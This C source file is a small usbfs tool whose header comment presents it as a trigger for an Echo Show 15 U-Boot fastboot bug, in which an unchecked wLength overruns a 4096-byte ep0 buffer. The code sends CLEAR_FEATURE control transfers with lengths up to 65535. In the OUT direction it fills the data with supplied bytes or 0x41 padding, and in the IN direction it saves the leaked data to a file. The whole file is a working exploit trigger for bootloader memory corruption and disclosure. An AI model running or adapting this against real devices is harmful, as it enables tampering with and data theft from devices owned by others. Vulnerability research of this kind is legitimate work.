/*
 * uurb - submit one synchronous control URB directly through usbfs.
 *
 * Usage: uurb <devpath> <length> <bRequestType> [infile] [outfile]
 *
 * Sends bRequest=1 (CLEAR_FEATURE), wValue=0, wIndex=0x81 for IN (0x80 bit
 * set) or 0x01 for OUT, with the given wLength.  Input is the file written
 * after the 8-byte setup packet; output is the data actually transferred.
 *
 * The Echo Show 15 fastboot bug is triggered by wLength > 4096 (up to
 * 65535): U-Boot's fastboot_setup() returns wLength unchecked and
 * composite_setup() queues its shared 4096-byte ep0 buffer for that length.
 *
 * Build: cc -O2 -Wall -Wextra -o uurb uurb.c
 */
#include <errno.h>
#include <fcntl.h>
#include <linux/usbdevice_fs.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <unistd.h>

int main(int argc, char **argv)
{
    if (argc < 4) {
        fprintf(stderr, "usage: %s devpath len bRequestType [infile] [outfile]\n", argv[0]);
        return 1;
    }
    const char *path = argv[1];
    int len = atoi(argv[2]);
    int rt = (int)strtol(argv[3], NULL, 0);
    const char *inf = argc > 4 && strcmp(argv[4], "-") ? argv[4] : NULL;
    const char *outf = argc > 5 ? argv[5] : NULL;
    int in = (rt & 0x80) != 0;
    if (len < 0 || len > 65535) {
        fprintf(stderr, "len out of range\n");
        return 1;
    }

    int fd = open(path, O_RDWR);
    if (fd < 0) {
        perror("open");
        return 1;
    }
    int tot = 8 + len;
    unsigned char *buf = calloc(1, (size_t)tot);
    if (!buf) {
        perror("calloc");
        close(fd);
        return 1;
    }
    if (!in && inf) {
        FILE *f = fopen(inf, "rb");
        if (!f) {
            perror("infile");
            free(buf);
            close(fd);
            return 1;
        }
        if (fread(buf + 8, 1, (size_t)len, f) != (size_t)len) {
            fprintf(stderr, "short read from %s\n", inf);
            fclose(f);
            free(buf);
            close(fd);
            return 1;
        }
        fclose(f);
    } else if (!in) {
        memset(buf + 8, 0x41, (size_t)len);
    }

    /* setup packet */
    buf[0] = (unsigned char)rt;
    buf[1] = 0x01;                               /* bRequest = CLEAR_FEATURE */
    buf[2] = 0;
    buf[3] = 0;                                  /* wValue = 0 (ENDPOINT_HALT) */
    buf[4] = in ? 0x81 : 0x01;                   /* wIndex: ep address */
    buf[5] = 0;
    buf[6] = (unsigned char)(len & 0xff);
    buf[7] = (unsigned char)((len >> 8) & 0xff);

    struct usbdevfs_urb u;
    memset(&u, 0, sizeof(u));
    u.type = USBDEVFS_URB_TYPE_CONTROL;
    u.endpoint = 0;
    u.buffer = buf;
    u.buffer_length = (unsigned int)tot;
    u.usercontext = (void *)0x12345678;
    if (ioctl(fd, USBDEVFS_SUBMITURB, &u) < 0) {
        fprintf(stderr, "SUBMITURB: errno=%d (%s)\n", errno, strerror(errno));
        free(buf);
        close(fd);
        return 2;
    }
    struct usbdevfs_urb *up = NULL;
    if (ioctl(fd, USBDEVFS_REAPURB, &up) < 0) {
        fprintf(stderr, "REAPURB: errno=%d (%s)\n", errno, strerror(errno));
        free(buf);
        close(fd);
        return 3;
    }
    int n = up->actual_length;
    fprintf(stderr, "reaped urb=%p status=%d actual_length=%d errcnt=%d\n",
            (void *)up, up->status, n, up->error_count);
    if (outf && n > 0) {
        FILE *f = fopen(outf, "wb");
        if (!f) {
            perror("outfile");
            free(buf);
            close(fd);
            return 1;
        }
        fwrite(buf + 8, 1, (size_t)n, f);
        fclose(f);
    }
    free(buf);
    close(fd);
    return 0;
}
